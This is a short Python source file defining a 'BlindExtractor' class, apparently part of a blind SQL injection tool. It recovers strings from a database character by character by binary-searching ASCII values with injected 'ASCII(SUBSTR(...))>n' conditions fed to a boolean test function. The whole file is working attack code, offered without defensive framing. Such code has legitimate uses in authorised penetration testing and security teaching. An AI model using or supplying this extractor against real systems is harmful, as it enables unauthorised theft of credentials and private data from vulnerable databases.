class BlindExtractor:
    """Bisection char-by-char extraction via boolean test function."""
    def __init__(self, test_fn, max_string=48):
        self.test = test_fn
        self.max_string = max_string

    def extract_char(self, expr, position):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            cond = f"ASCII(SUBSTR(({expr}),{position},1))>{mid}"
            try:
                if self.test(cond):
                    lo = mid + 1
                else:
                    hi = mid
            except Exception:
                return None
        return chr(lo) if 32 <= lo <= 126 else None

    def extract_string(self, expr, max_len=None):
        max_len = max_len or self.max_string
        result = []
        for pos in range(1, max_len + 1):
            ch = self.extract_char(expr, pos)
            if ch is None: break
            result.append(ch)
        return "".join(result)
